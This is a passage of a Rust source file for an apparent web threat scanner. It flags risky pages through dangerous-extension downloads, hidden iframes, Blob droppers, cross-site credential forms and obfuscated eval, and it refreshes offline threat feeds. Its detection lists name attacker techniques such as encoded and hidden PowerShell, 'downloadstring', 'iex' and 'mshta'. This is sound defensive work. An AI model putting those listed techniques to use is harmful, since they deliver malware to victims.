            "DANGEROUS_PAYLOAD_DOWNLOAD",
            "malware",
            "low",
            10,
            format!("官方分发域直接下载可执行文件 {extension}"),
        );
        return;
    }
    let critical = input.domain_changed || by_type;
    collector.push(
        "DANGEROUS_PAYLOAD_DOWNLOAD",
        "malware",
        if critical { "critical" } else { "high" },
        if critical { 65 } else { 50 },
        format!("链接直接下载可执行文件 {extension}"),
    );
}

fn extension_in_url(raw: &str) -> Option<String> {
    let parsed = Url::parse(raw.trim()).ok()?;
    let path = parsed.path().to_ascii_lowercase();
    let file = path.rsplit('/').next().unwrap_or("");
    DANGEROUS_EXTS
        .iter()
        .find(|extension| file.ends_with(**extension))
        .map(|extension| extension.to_string())
}

/// 在自由文本中查找危险扩展名：要求它像真实文件后缀。
/// 命中位置之后不能是字母数字 / `.` / `-`，之前必须是文件名允许字符，
/// 因此 `.scroll` / `.screen` / `.exec(` / `<img` 都不会误命中。
fn extension_in_text(text: &str) -> Option<String> {
    let lower = text.to_ascii_lowercase();
    for extension in DANGEROUS_EXTS {
        let mut cursor = 0usize;
        while let Some(found) = lower[cursor..].find(extension) {
            let start = cursor + found;
            let end = start + extension.len();
            let after_ok = lower[end..]
                .chars()
                .next()
                .map(|next| !next.is_ascii_alphanumeric() && next != '.' && next != '-')
                .unwrap_or(true);
            // 扩展名前的点号之前应当是文件名主体。使用 `is_alphanumeric()`
            // 而非 `is_ascii_alphanumeric()`：中文文件名（`修复补丁.exe`）同样是真实载荷，
            // 只认 ASCII 会漏掉绝大多数国内仿冒下载站。
            let before_ok = lower[..start]
                .chars()
                .next_back()
                .map(|prev| prev.is_alphanumeric() || prev == '_')
                .unwrap_or(false);
            if after_ok && before_ok {
                return Some((*extension).to_string());
            }
            cursor = end.max(start + 1);
        }
    }
    None
}

fn check_meta_refresh(html_lower: &str, collector: &mut SignalCollector) {
    let mut cursor = 0usize;
    while let Some(start) = netcore::find_tag_start(html_lower, cursor, "meta") {
        let Some(end) = netcore::find_tag_end(html_lower, start) else {
            break;
        };
        let tag = &html_lower[start..=end];
        let is_refresh = netcore::attr(tag, "http-equiv")
            .map(|value| value.eq_ignore_ascii_case("refresh"))
            .unwrap_or(false);
        if is_refresh {
            let content = netcore::attr(tag, "content")
                .unwrap_or_default()
                .to_ascii_lowercase();
            let target = content
                .split_once("url=")
                .map(|(_, value)| value.trim().trim_matches(|ch| ch == '\'' || ch == '"'))
                .unwrap_or(content.as_str());
            if target.starts_with("data:")
                || target.starts_with("javascript:")
                || extension_in_text(target).is_some()
            {
                collector.push(
                    "META_REFRESH_EXECUTABLE",
                    "malware",
                    "critical",
                    60,
                    "页面通过 meta refresh 跳转到可执行文件或危险协议",
                );
            }
        }
        cursor = end + 1;
    }
}

/// 常见合规第三方 iframe：统计 / 验证码 / 支付组件，不做隐藏跨域告警。
const ALLOWED_IFRAME_HOSTS: &[&str] = &[
    "googletagmanager.com",
    "doubleclick.net",
    "recaptcha.net",
    "challenges.cloudflare.com",
    "hcaptcha.com",
    "js.stripe.com",
];

/// 解析 iframe src（支持 `//host/path` 协议相对写法）。
fn resolve_iframe_src(src: &str, final_url: &str) -> Option<Url> {
    let src = src.trim();
    if src.is_empty() {
        return None;
    }
    if src.starts_with("//") {
        return Url::parse(&format!("https:{src}")).ok();
    }
    let base = Url::parse(final_url).ok();
    match base {
        Some(base) => base.join(src).ok(),
        None => Url::parse(src).ok(),
    }
}

/// CSS 属性精确匹配：`width:0` 不能误命中 `border-width:0`。
fn style_has_property(style: &str, property: &str, value: &str) -> bool {
    style.split(';').any(|decl| {
        let decl = decl.trim();
        let Some((name, val)) = decl.split_once(':') else {
            return false;
        };
        name.trim().eq_ignore_ascii_case(property)
            && val.trim().eq_ignore_ascii_case(value)
    })
}

fn check_hidden_iframes(
    html_lower: &str,
    final_url: &str,
    registered: &str,
    collector: &mut SignalCollector,
) {
    let mut cursor = 0usize;
    while let Some(start) = netcore::find_tag_start(html_lower, cursor, "iframe") {
        let Some(end) = netcore::find_tag_end(html_lower, start) else {
            break;
        };
        let tag = &html_lower[start..=end];
        let style = netcore::attr(tag, "style").unwrap_or_default();
        let hidden = ["width", "height"].iter().any(|name| {
            netcore::attr(tag, name)
                .map(|value| value.trim() == "0")
                .unwrap_or(false)
        }) || netcore::has_attr(tag, "hidden")
            || style_has_property(&style, "display", "none")
            || style_has_property(&style, "visibility", "hidden")
            || style_has_property(&style, "width", "0")
            || style_has_property(&style, "height", "0");
        if hidden {
            if let Some(src) = netcore::attr(tag, "src") {
                if let Some(parsed) = resolve_iframe_src(&src, final_url) {
                    let iframe_host =
                        netcore::normalized_host(&parsed).unwrap_or_default();
                    let allowed = ALLOWED_IFRAME_HOSTS
                        .iter()
                        .any(|domain| host_matches_domain(&iframe_host, domain));
                    let iframe_registered = netcore::registrable_domain(&iframe_host);
                    if !allowed
                        && !iframe_registered.is_empty()
                        && !registered.is_empty()
                        && iframe_registered != registered
                    {
                        collector.push(
                            "HIDDEN_CROSS_ORIGIN_IFRAME",
                            "malware",
                            "medium",
                            25,
                            "隐藏 iframe 加载跨主域内容",
                        );
                        return;
                    }
                }
            }
        }
        cursor = end + 1;
    }
}

fn check_blob_dropper(html_lower: &str, collector: &mut SignalCollector) {
    // 只在 <script> 块内判断：正文里的 "download" 字样不构成投毒
    let hit = script_blocks(html_lower).iter().any(|block| {
        if !block.contains("createobjecturl") {
            return false;
        }
        // 必须有明确的下载属性赋值（避免 `element.download` 之外的误命中）
        let assigns_download = block.contains(".download =")
            || block.contains(".download=")
            || block.contains("setattribute('download'")
            || block.contains("setattribute(\"download\"");
        if !assigns_download {
            return false;
        }
        extension_in_text(block).is_some()
    });
    if hit {
        collector.push(
            "BLOB_EXECUTABLE_DROPPER",
            "malware",
            "critical",
            60,
            "脚本通过 Blob 下载可执行文件",
        );
    }
}

fn check_cross_origin_form(
    html_lower: &str,
    registered: &str,
    collector: &mut SignalCollector,
) {
    let mut cursor = 0usize;
    while let Some(start) = netcore::find_tag_start(html_lower, cursor, "form") {
        let Some(end) = netcore::find_tag_end(html_lower, start) else {
            break;
        };
        let tag = &html_lower[start..=end];
        let action = netcore::attr(tag, "action").unwrap_or_default();
        let action = resolve_action(&action);
        if let Some(action_url) = action {
            if let Ok(parsed) = Url::parse(&action_url) {
                let action_host = netcore::normalized_host(&parsed).unwrap_or_default();
                let action_registered = netcore::registrable_domain(&action_host);
                if !action_registered.is_empty()
                    && !registered.is_empty()
                    && action_registered != registered
                {
                    let block_end = html_lower[end + 1..]
                        .find("</form>")
                        .map(|offset| end + 1 + offset)
                        .unwrap_or(html_lower.len());
                    let block = &html_lower[end + 1..block_end];
                    if has_password_input(block) || block_has_sensitive_input(block) {
                        collector.push(
                            "CROSS_ORIGIN_CRED_FORM",
                            "behavior",
                            "critical",
                            60,
                            "表单将密码/敏感信息跨站提交到其他主域",
                        );
                        return;
                    }
                }
            }
        }
        cursor = end + 1;
    }
}

/// 解析表单 action：支持绝对地址与 `//host/path` 协议相对写法。
fn resolve_action(action: &str) -> Option<String> {
    let action = action.trim();
    if action.is_empty() {
        return None;
    }
    if action.starts_with("//") {
        return Some(format!("https:{action}"));
    }
    if action.starts_with("http://") || action.starts_with("https://") {
        return Some(action.to_string());
    }
    None
}

fn check_obfuscated_eval(html_lower: &str, collector: &mut SignalCollector) {
    let mut hit = html_lower.contains("eval(atob(")
        || html_lower.contains("eval(unescape(")
        || html_lower.contains("function(atob(")
        || html_lower.contains("document.write(unescape(")
        || (html_lower.contains("eval(function(p,a,c,k,e,d)")
            && html_lower.contains("<script src="));
    if !hit {
        hit = has_from_char_code_run(html_lower, 40);
    }
    if hit {
        collector.push(
            "OBFUSCATED_EVAL_CHAIN",
            "behavior",
            "high",
            35,
            "检测到高强度混淆执行链",
        );
    }
}

/// `String.fromCharCode(104, 101, 108, ...)` 混淆：统计逗号分隔的数字参数个数。
/// 只有参数数量 >= min_args 才判定为混淆，绝不因单个数字误报。
fn has_from_char_code_run(html_lower: &str, min_args: usize) -> bool {
    let needle = "string.fromcharcode(";
    let mut cursor = 0usize;
    while let Some(found) = html_lower[cursor..].find(needle) {
        let args_start = cursor + found + needle.len();
        let rest = &html_lower[args_start..];
        let Some(close) = rest.find(')') else {
            cursor = args_start.max(cursor + 1);
            continue;
        };
        let args = &rest[..close];
        let count = args
            .split(',')
            .filter(|part| {
                let token = part.trim();
                if token.is_empty() {
                    return false;
                }
                if let Some(hex) = token
                    .strip_prefix("0x")
                    .or_else(|| token.strip_prefix("0X"))
                {
                    return !hex.is_empty() && hex.chars().all(|ch| ch.is_ascii_hexdigit());
                }
                token.chars().all(|ch| ch.is_ascii_digit())
            })
            .count();
        if count >= min_args {
            return true;
        }
        cursor = args_start + close;
    }
    false
}

fn check_scareware_or_clickfix(html_lower: &str, collector: &mut SignalCollector) {
    // 载荷链接：必须带扩展名边界（`.scr` / `.img` 不能裸 contains）
    let has_payload_link = extension_in_text(html_lower).is_some();
    let scareware = has_payload_link
        && SCAREWARE_PHRASES
            .iter()
            .any(|phrase| html_lower.contains(phrase));

    // ClickFix：只在 <script> 块内，复制到剪贴板的文本同时具备明确恶意隐藏执行特征
    let clickfix = script_blocks(html_lower).iter().any(|block| {
        if !block.contains("clipboard.writetext") {
            return false;
        }
        [
            "mshta",
            "-w hidden",
            "-windowstyle hidden",
            "-enc",
            "-encodedcommand",
            "downloadstring",
            "iex ",
            "executionpolicy bypass",
        ]
        .iter()
        .any(|marker| block.contains(marker))
    });
    if scareware || clickfix {
        collector.push(
            "SCAREWARE_OR_CLICKFIX",
            "behavior",
            "critical",
            65,
            "检测到恐吓话术或 ClickFix 剪贴板投毒",
        );
    }
}

fn whois_created_days(whois: &Value) -> Option<i64> {
    let raw = whois.get("creationDate").and_then(Value::as_str)?;
    let (year, month, day) = parse_date(raw)?;
    let created = days_from_civil(year, month, day) * 86_400_000;
    Some((kv::now_millis() - created) / 86_400_000)
}

fn parse_date(raw: &str) -> Option<(i64, i64, i64)> {
    let text = raw.trim();
    if let Some((year, month, day)) = parse_iso_date(text) {
        return Some((year, month, day));
    }
    let lower = text.to_ascii_lowercase();
    let months = [
        ("jan", 1),
        ("feb", 2),
        ("mar", 3),
        ("apr", 4),
        ("may", 5),
        ("jun", 6),
        ("jul", 7),
        ("aug", 8),
        ("sep", 9),
        ("oct", 10),
        ("nov", 11),
        ("dec", 12),
    ];
    let month = months
        .iter()
        .find(|(name, _)| lower.contains(name))
        .map(|(_, value)| *value)?;
    let mut year = None;
    let mut day = None;
    for token in lower.split(|ch: char| !ch.is_ascii_digit()) {
        if token.len() == 4 {
            year = token.parse::<i64>().ok();
        } else if token.len() <= 2 {
            if let Ok(value) = token.parse::<i64>() {
                if (1..=31).contains(&value) && day.is_none() {
                    day = Some(value);
                }
            }
        }
    }
    Some((year?, month, day.unwrap_or(1)))
}

fn parse_iso_date(text: &str) -> Option<(i64, i64, i64)> {
    let bytes = text.as_bytes();
    if bytes.len() < 10 {
        return None;
    }
    for start in 0..=bytes.len() - 10 {
        let window = &bytes[start..start + 10];
        // 支持 `-`、`.`、`/` 三种日期分隔符（WHOIS 各注册局格式不统一）
        let sep = window[4];
        if (sep != b'-' && sep != b'.' && sep != b'/') || window[7] != sep {
            continue;
        }
        if !window[..4].iter().all(u8::is_ascii_digit)
            || !window[5..7].iter().all(u8::is_ascii_digit)
            || !window[8..10].iter().all(u8::is_ascii_digit)
        {
            continue;
        }
        let year = text[start..start + 4].parse::<i64>().ok()?;
        let month = text[start + 5..start + 7].parse::<i64>().ok()?;
        let day = text[start + 8..start + 10].parse::<i64>().ok()?;
        if (1..=12).contains(&month) && (1..=31).contains(&day) {
            return Some((year, month, day));
        }
    }
    None
}

fn days_from_civil(year: i64, month: i64, day: i64) -> i64 {
    let year = if month <= 2 { year - 1 } else { year };
    let era = if year >= 0 { year } else { year - 399 } / 400;
    let year_of_era = year - era * 400;
    let shifted_month = (month + 9) % 12;
    let day_of_year = (153 * shifted_month + 2) / 5 + day - 1;
    let day_of_era = year_of_era * 365 + year_of_era / 4 - year_of_era / 100 + day_of_year;
    era * 146_097 + day_of_era - 719_468
}

fn excessive_subdomain_credential(host: &str, registered: &str) -> bool {
    let subdomain = host.strip_suffix(registered).unwrap_or("").trim_matches('.');
    let labels: Vec<&str> = subdomain.split('.').filter(|item| !item.is_empty()).collect();
    if labels.len() < 4 {
        return false;
    }
    [
        "login", "signin", "verify", "secure", "account", "wallet", "auth", "bank", "pay",
    ]
    .iter()
    .any(|keyword| host.contains(keyword))
}

/// 信任判定：剥离 `www.` 与端口后做精确 / 子域后缀匹配。
/// 绝不用 `registrable_domain` 比较——否则信任 `myblog.github.io` 会放行全站 `*.github.io`。
fn is_trusted(host: &str, trusted_domains: &[String]) -> bool {
    if host.is_empty() {
        return false;
    }
    let host = netcore::normalize_host_for_compare(host);
    let host = host_key(&host).to_string();
    trusted_domains.iter().any(|entry| {
        let entry = entry.trim().to_ascii_lowercase();
        let entry = entry.trim_start_matches("*.").trim_end_matches('.');
        if entry.is_empty() {
            return false;
        }
        let entry_host = if entry.contains("://") {
            host_of(entry)
        } else {
            entry
                .split('/')
                .next()
                .unwrap_or(entry)
                .split(':')
                .next()
                .unwrap_or(entry)
                .to_string()
        };
        let entry_host = host_key(&netcore::normalize_host_for_compare(&entry_host)).to_string();
        if entry_host.is_empty() {
            return false;
        }
        host_matches_domain(&host, &entry_host)
    })
}

/// 云端信号合并：保留本地结果，重新计算分数 / 等级 / 摘要。
pub fn apply_cloud_signals(report: &Value, extra: Vec<ThreatSignal>) -> Value {
    let mut signals: Vec<ThreatSignal> = report
        .get("signals")
        .and_then(Value::as_array)
        .map(|items| items.iter().filter_map(ThreatSignal::from_json).collect())
        .unwrap_or_default();
    for signal in extra {
        if !signals.iter().any(|item| item.code == signal.code) {
            signals.push(signal);
        }
    }
    let analyzed = report
        .get("analyzed")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    let trusted = report
        .get("trusted")
        .and_then(Value::as_bool)
        .unwrap_or(false);
    let feeds_updated = report.get("feedsUpdatedAt").and_then(Value::as_i64);
    finalize(signals, analyzed, trusted, feeds_updated)
}

fn finalize(
    signals: Vec<ThreatSignal>,
    analyzed: bool,
    trusted: bool,
    feeds_updated: Option<i64>,
) -> Value {
    let score = signals
        .iter()
        .map(|signal| signal.weight)
        .sum::<u32>()
        .min(100);
    let mut categories: Vec<String> = Vec::new();
    for signal in &signals {
        if !categories.iter().any(|item| item == &signal.category) {
            categories.push(signal.category.clone());
        }
    }
    // 只有「情报库 critical 命中」才强制 danger：
    // 其余 critical 走分数阈值，VirusTotal 单引擎 high/55 才能正确落入 caution。
    let has_intel_critical = signals
        .iter()
        .any(|signal| signal.category == "intel" && signal.severity == "critical");
    let level = if has_intel_critical || score >= 60 {
        "danger"
    } else if score >= 25 {
        "caution"
    } else if analyzed {
        "safe"
    } else {
        "unknown"
    };
    let summary = build_summary(level, &signals);
    let signal_values: Vec<Value> = signals.iter().map(ThreatSignal::to_json).collect();
    json!({
        "level": level,
        "score": score,
        "categories": categories,
        "signals": signal_values,
        "summary": summary,
        "trusted": trusted,
        "analyzed": analyzed,
        "feedsUpdatedAt": feeds_updated,
        "checkedAt": kv::now_millis()
    })
}

fn build_summary(level: &str, signals: &[ThreatSignal]) -> String {
    if level == "safe" {
        return "未发现明显钓鱼、病毒或恶意行为风险".to_string();
    }
    if level == "unknown" {
        return "未能完成页面分析，且未命中本地威胁情报".to_string();
    }
    let critical = signals
        .iter()
        .find(|signal| signal.severity == "critical")
        .or_else(|| signals.iter().max_by_key(|signal| signal.weight));
    let Some(signal) = critical else {
        return "存在安全疑点".to_string();
    };
    if level == "caution" {
        return format!("存在安全疑点：{}", signal.message);
    }
    if signal.code.starts_with("CLOUD_") {
        return format!("云端威胁情报：{}", signal.message);
    }
    match signal.category.as_str() {
        "intel" => {
            if signal.code.contains("PHISH") {
                format!("疑似钓鱼网站：{}", signal.message)
            } else {
                format!("恶意网址：{}", signal.message)
            }
        }
        "phishing" => format!("疑似钓鱼网站：{}", signal.message),
        "malware" => format!("存在恶意下载风险：{}", signal.message),
        _ => format!("存在恶意行为风险：{}", signal.message),
    }
}

// ---------------------------------------------------------------------------
// Layer 2：本地离线威胁情报库
// ---------------------------------------------------------------------------

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct FeedSourceStatus {
    pub name: String,
    pub count: usize,
    pub updated_at: i64,
    pub error: Option<String>,
}

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct ThreatFeedSnapshot {
    /// 兼容旧缓存：URLhaus + OpenPhish 的并集（仅反序列化时读入）。
    #[serde(default)]
    pub urls: HashSet<String>,
    /// URLhaus 精确 URL（恶意分发页 / 载荷链接）。
    #[serde(default)]
    pub urlhaus_urls: HashSet<String>,
    /// OpenPhish 精确钓鱼 URL。
    #[serde(default)]
    pub openphish_urls: HashSet<String>,
    /// 恶意主机：**仅收录原始公网 IP 宿主**，绝不收录共享托管平台的域名。
    #[serde(default)]
    pub malware_hosts: HashSet<String>,
    #[serde(default)]
    pub phishing_hosts: HashSet<String>,
    #[serde(default)]
    pub updated_at: i64,
    #[serde(default)]
    pub sources: Vec<FeedSourceStatus>,
}

impl ThreatFeedSnapshot {
    fn has_any(&self) -> bool {
        !self.urls.is_empty()
            || !self.urlhaus_urls.is_empty()
            || !self.openphish_urls.is_empty()
            || !self.malware_hosts.is_empty()
            || !self.phishing_hosts.is_empty()
    }

    /// 精确 URL 是否命中 URLhaus 集合。
    /// O(1) `HashSet::contains`：旧实现遍历 + 临时 `Vec` 归因，
    /// 全库扫描下是 O(N×M) 的热点。
    fn urlhaus_hit(&self, key: &str) -> bool {
        if self.urlhaus_urls.contains(key) {
            return true;
        }
        // 旧快照只有并集字段时回退线性判断，但不再为每次查找分配 Vec
        self.urls.contains(key) && !self.openphish_urls.contains(key)
    }

    fn total_urls(&self) -> usize {
        let mut set: HashSet<&String> = HashSet::new();
        set.extend(self.urlhaus_urls.iter());
        set.extend(self.openphish_urls.iter());
        set.extend(self.urls.iter());
        set.len()
    }

    /// 清洗旧缓存里的主机黑名单：只保留原始 IP。
    /// URLhaus 曾把每条恶意 URL 的 host 全量写入 `malware_hosts`，
    /// 导致 github.com / drive.google.com / cdn.discordapp.com 等共享平台整站标红。
    fn sanitize_malware_hosts(&mut self) {
        self.malware_hosts
            .retain(|host| host.parse::<std::net::IpAddr>().is_ok());
        // 旧 `urls` 并集已拆分到两个来源集合，清洗后不再需要。
        // 必须两个源都成功迁入（`&&`）才清空：只成功一个时清掉旧并集，
        // 会让失败那一源的旧数据在重启后彻底丢失。
        if !self.urlhaus_urls.is_empty() && !self.openphish_urls.is_empty() {
            self.urls.clear();
        }
    }
}

/// 刷新全部源失败后的强制冷却时间：避免无退避地反复下载 45 秒的大文件。
const FEED_RETRY_COOLDOWN_MS: i64 = 10 * 60 * 1000;

pub struct ThreatFeedStore {
    dir: RwLock<PathBuf>,
    snapshot: RwLock<Arc<ThreatFeedSnapshot>>,
    /// 必须用 Arc 才能把守卫 `move` 进 spawn 的异步闭包内部；
    /// 若只在 `if` 里临时持有，守卫会在行尾立刻 Drop 并把标记复位，
    /// 导致「每扫 1 条书签就并发派生 1 个刷新任务」的并发风暴。
    refreshing: Arc<AtomicBool>,
    /// 上次尝试刷新的时间戳（含失败），用于失败退避。
    last_attempt_at: Mutex<i64>,
}

/// `refreshing` 的 RAII 守卫（持有 Arc，可 move 进异步任务）。
/// 任务结束、被取消或 panic 时都会复位，避免单飞标记永久卡死。
struct OwnedRefreshGuard(Arc<AtomicBool>);

impl OwnedRefreshGuard {
    /// 尝试抢占刷新权；已被占用返回 `None`（调用方必须保持活到任务结束）。
    fn acquire(flag: &Arc<AtomicBool>) -> Option<Self> {
        flag.compare_exchange(false, true, Ordering::AcqRel, Ordering::Acquire)
            .ok()
            .map(|_| Self(flag.clone()))
    }
}

impl Drop for OwnedRefreshGuard {
    fn drop(&mut self) {
        self.0.store(false, Ordering::Release);
    }
}

impl ThreatFeedStore {
    /// 冷启动只读本地 snapshot.json，绝不发网络请求。
    pub fn load(dir: PathBuf) -> Self {
        let snapshot = read_snapshot_file(&dir).unwrap_or_default();
        Self {
            dir: RwLock::new(dir),
            snapshot: RwLock::new(Arc::new(snapshot)),
            refreshing: Arc::new(AtomicBool::new(false)),
            last_attempt_at: Mutex::new(0),
        }
    }

    pub fn snapshot(&self) -> Arc<ThreatFeedSnapshot> {
        self.snapshot
            .read()
            .map(|guard| guard.clone())
            .unwrap_or_else(|_| Arc::new(ThreatFeedSnapshot::default()))
    }

    pub fn needs_refresh(&self) -> bool {
        let snapshot = self.snapshot();
        !snapshot.has_any()
            || snapshot.updated_at <= 0
            || kv::now_millis() - snapshot.updated_at > FEED_TTL_MS
    }

    pub fn status(&self) -> Value {
        let snapshot = self.snapshot();
        json!({
            "updatedAt": snapshot.updated_at,
            "stale": self.needs_refresh(),
            "refreshing": self.refreshing.load(Ordering::Relaxed),
            "totalUrls": snapshot.total_urls(),
            "malwareHosts": snapshot.malware_hosts.len(),
            "phishingHosts": snapshot.phishing_hosts.len(),
            "sources": snapshot.sources
        })
    }

    /// 数据目录切换后重新指向新的 `threat_feeds/` 并懒加载。
    /// 目录未变时直接返回，避免反复读取大文件。
    pub fn rebase(&self, dir: PathBuf) {
        let unchanged = self
            .dir
            .read()
            .map(|guard| *guard == dir)
            .unwrap_or(false);
        if unchanged {
            return;
        }
        if let Ok(mut guard) = self.dir.write() {
            *guard = dir.clone();
        }
        let snapshot = read_snapshot_file(&dir).unwrap_or_default();
        if let Ok(mut guard) = self.snapshot.write() {
            *guard = Arc::new(snapshot);
        }
    }

    /// 首次巡检 / 后台任务：缓存过期时异步刷新，单飞防并发。
    pub fn ensure_fresh_background(self: &Arc<Self>, client: reqwest::Client) {
        if !self.needs_refresh() {
            return;
        }
        // 失败退避：上一次尝试全部源失败后至少冷却 10 分钟，
        // 否则站点不可达时会无退避地反复下载大文件（手动同步不受此限）。
        if let Ok(last) = self.last_attempt_at.lock() {
            let last = *last;
            if last > 0 && kv::now_millis() - last < FEED_RETRY_COOLDOWN_MS {
                return;
            }
        }
        let Some(guard) = OwnedRefreshGuard::acquire(&self.refreshing) else {
            return;
        };
        let store = self.clone();
        tauri::async_runtime::spawn(async move {
            // 守卫必须 move 进闭包并存活到任务结束（含取消 / panic）才复位，
            // 不能在 `if` 里就地持有，否则标记立刻复位会引发并发刷新风暴。
            let _guard = guard;
            let _ = store.refresh_snapshot(&client).await;
        });
    }

    /// 手动同步：始终拉取，返回最新状态（单源失败不影响其余源）。
    pub async fn refresh(&self, client: &reqwest::Client) -> Value {
        let Some(_guard) = OwnedRefreshGuard::acquire(&self.refreshing) else {
            return self.status();
        };
        let _ = self.refresh_snapshot(client).await;
        self.status()
    }

    async fn refresh_snapshot(&self, client: &reqwest::Client) -> Result<(), String> {
        // 任务开始时锁定目录：期间切换 dataDir 就不再写旧目录
        let started_dir = self.dir.read().map(|guard| guard.clone()).ok();
        let old = self.snapshot();
        let now = kv::now_millis();
        let mut next = ThreatFeedSnapshot {
            // 旧版本只写了 legacy `urls`：全部源失败时必须原样保留，绝不能清零
            urls: old.urls.clone(),
            urlhaus_urls: old.urlhaus_urls.clone(),
            openphish_urls: old.openphish_urls.clone(),
            malware_hosts: old.malware_hosts.clone(),
            phishing_hosts: old.phishing_hosts.clone(),
            updated_at: old.updated_at,
            sources: Vec::new(),
        };

        // 三个源并发抓取：串行最坏要 3×15s，并发后总耗时约等于最慢的单源。
        // 注意：tokio 未启用 `macros` feature，不能用 `tokio::join!`，
        // 改为各自 spawn（Client 内部是 Arc，克隆极廉价）后逐个 join。
        let urlhaus_task = tokio::spawn({
            let client = client.clone();
            async move { fetch_feed_text(&client, URLHAUS_FEED).await }
        });
        let openphish_task = tokio::spawn({
            let client = client.clone();
            async move { fetch_feed_text(&client, OPENPHISH_FEED).await }
        });
        let army_task = tokio::spawn({
            let client = client.clone();
            async move { fetch_feed_text(&client, PHISHING_ARMY_FEED).await }
        });

        let urlhaus_res = join_feed_task(urlhaus_task, "URLhaus").await;
        let openphish_res = join_feed_task(openphish_task, "OpenPhish").await;
        let army_res = join_feed_task(army_task, "Phishing Army").await;

        let mut any_success = false;
        // 只有「URLhaus 与 OpenPhish 都成功」时才能清空 legacy `urls`：
        // 若仅其中一方成功，另一方处于失败保留态，此时清空会把失败方的旧
        // 精确 URL 记录一并抹掉，导致已命中的恶意链接突然不再告警。
        let mut both_url_sources_ok = true;

        // URLhaus：精确 URL + 原始公网 IP 宿主
        match urlhaus_res {
            Ok(text) => {
                let (urls, hosts) = parse_url_feed(&text);
                next.sources.push(FeedSourceStatus {
                    name: "URLhaus".to_string(),
                    count: urls.len(),
                    updated_at: now,
                    error: None,
                });
                // 各源独立替换，来源归因不再混淆
                next.urlhaus_urls = urls;
                next.malware_hosts = hosts;
                any_success = true;
            }
            Err(err) => {
                both_url_sources_ok = false;
                next.sources.push(preserved_source(&old, "URLhaus", err))
            }
        }

        // OpenPhish：钓鱼 URL
        match openphish_res {
            Ok(text) => {
                let (urls, _) = parse_url_feed(&text);
                next.sources.push(FeedSourceStatus {
                    name: "OpenPhish".to_string(),
                    count: urls.len(),
                    updated_at: now,
                    error: None,
                });
                next.openphish_urls = urls;
                any_success = true;
            }
            Err(err) => {
                both_url_sources_ok = false;
                next.sources.push(preserved_source(&old, "OpenPhish", err))
            }
        }

        // Phishing Army：钓鱼域名
        match army_res {
            Ok(text) => {
                next.phishing_hosts = parse_host_feed(&text);
                any_success = true;
                next.sources.push(FeedSourceStatus {
                    name: "Phishing Army".to_string(),
                    count: next.phishing_hosts.len(),
                    updated_at: now,
                    error: None,
                });
            }
            Err(err) => next.sources.push(preserved_source(&old, "Phishing Army", err)),
        }

        if any_success {
            next.updated_at = now;
            // 只有两个精确 URL 源都成功时，legacy `urls` 才可以安全清空
            if both_url_sources_ok {
                next.urls.clear();
            }
        } else if let Ok(mut last) = self.last_attempt_at.lock() {
            // 全部源失败：记录时间戳，后台自动重试进入 10 分钟冷却
            *last = now;
        }

        // 切换了 dataDir 就不再写旧目录
        let dir_unchanged = match (started_dir, self.dir.read().map(|g| g.clone())) {
            (Some(started), Ok(current)) => started == current,
            _ => false,
        };
        if !dir_unchanged {
            return Ok(());
        }
        self.persist(&next).await?;
        if let Ok(mut guard) = self.snapshot.write() {
            *guard = Arc::new(next);
        }
        Ok(())
    }

    /// 原子落盘：先写唯一临时文件再 rename，避免并发写同一个 tmp 互相截断。
    async fn persist(&self, snapshot: &ThreatFeedSnapshot) -> Result<(), String> {
        let dir = self
            .dir
            .read()
            .map(|guard| guard.clone())
            .map_err(|error| format!("威胁情报目录锁失败: {error}"))?;
        let bytes = serde_json::to_vec(snapshot).map_err(|error| error.to_string())?;
        netcore::run_blocking(move || {
            std::fs::create_dir_all(&dir)
                .map_err(|error| format!("创建威胁情报目录失败: {error}"))?;
            // 唯一后缀：Windows 上进程重启或多任务并发时不会撞同一个 tmp
            let tmp = dir.join(format!(
                "snapshot.{}.{}.tmp",
                std::process::id(),
                kv::now_millis()
            ));
            std::fs::write(&tmp, &bytes)
                .map_err(|error| format!("写入威胁情报缓存失败: {error}"))?;
            std::fs::rename(&tmp, dir.join("snapshot.json")).map_err(|error| {
                let _ = std::fs::remove_file(&tmp);
                format!("提交威胁情报缓存失败: {error}")
            })
        })
        .await?
    }
}

/// 等待单个情报源任务：JoinError（panic / 取消）转成普通错误字符串，
/// 不让线程池异常拖垮整次刷新。
async fn join_feed_task(
    task: tokio::task::JoinHandle<Result<String, String>>,
    name: &str,
) -> Result<String, String> {
    match task.await {
        Ok(result) => result,
        Err(error) => Err(format!("{name} 抓取任务异常: {error}")),
    }
}

fn preserved_source(old: &ThreatFeedSnapshot, name: &str, error: String) -> FeedSourceStatus {
    let previous = old.sources.iter().find(|source| source.name == name);
    let count = match name {
        "Phishing Army" => old.phishing_hosts.len(),
        _ => previous.map(|source| source.count).unwrap_or(0),
    };
    FeedSourceStatus {
        name: name.to_string(),
        count,
        updated_at: previous.map(|source| source.updated_at).unwrap_or(0),
        error: Some(error),
    }
}

/// 读取本地 snapshot.json。旧版本把普通域名整站塞进 `malware_hosts`，
/// 升级后必须在这里清洗，否则 GitHub / Google Drive / Discord CDN 会继续被误标红
/// 直到下次刷新（最长 6h）。
fn read_snapshot_file(dir: &Path) -> Option<ThreatFeedSnapshot> {
    let text = std::fs::read(dir.join("snapshot.json")).ok()?;
    let mut snapshot: ThreatFeedSnapshot = serde_json::from_slice(&text).ok()?;
    snapshot.sanitize_malware_hosts();
    Some(snapshot)
}

async fn fetch_feed_text(client: &reqwest::Client, url: &str) -> Result<String, String> {
    let response = client
        .get(url)
        .header("User-Agent", netcore::UA)
        .timeout(Duration::from_secs(FEED_TIMEOUT_SECS))
        .send()
        .await
        .map_err(|error| netcore::describe_request_error(&error))?;
    if !response.status().is_success() {
        return Err(format!("HTTP {}", response.status().as_u16()));
    }
    let bytes = netcore::read_body_limited(response, FEED_MAX_BYTES).await?;
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

fn feed_lines(text: &str) -> impl Iterator<Item = &str> {
    text.lines()
        .map(str::trim)
        .filter(|line| !line.is_empty() && !line.starts_with('#') && !line.starts_with('!'))
}

/// URL 型情报解析：返回 `(精确 URL 键集合, 公网 IP 宿主集合)`。
/// **绝不把普通域名加入主机黑名单**——共享托管平台（github.com / drive.google.com /
/// cdn.discordapp.com）上的一条恶意文件会让整个平台被误判。
fn parse_url_feed(text: &str) -> (HashSet<String>, HashSet<String>) {
    let mut urls = HashSet::new();
